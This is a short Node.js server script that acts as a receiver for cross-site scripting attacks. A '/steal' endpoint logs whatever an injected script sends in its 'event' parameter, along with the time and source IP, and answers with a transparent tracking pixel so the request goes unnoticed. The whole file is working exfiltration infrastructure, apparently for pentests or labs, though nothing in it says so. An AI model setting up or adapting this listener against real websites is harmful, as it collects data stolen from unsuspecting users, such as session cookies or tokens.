const http = require("http");

const server = http.createServer((req, res) => {
    const url = new URL(req.url, "http://localhost:9000");

    if (url.pathname === "/steal") {
        const event = url.searchParams.get("event");

        console.log("========== XSS EVENT ==========");
        console.log("Event:", event);
        console.log("Time:", new Date().toISOString());
        console.log("Source IP:", req.socket.remoteAddress);
        console.log("===============================");

        // Return a transparent 1x1 GIF
        const pixel = Buffer.from(
            "R0lGODlhAQABAAD/ACwAAAAAAQABAAACADs=",
            "base64"
        );

        res.writeHead(200, {
            "Content-Type": "image/gif",
            "Cache-Control": "no-store"
        });

        res.end(pixel);
        return;
    }

    res.writeHead(404);
    res.end("Not Found");
});

server.listen(9000, "0.0.0.0", () => {
    console.log("Listener running on port 9000...");
});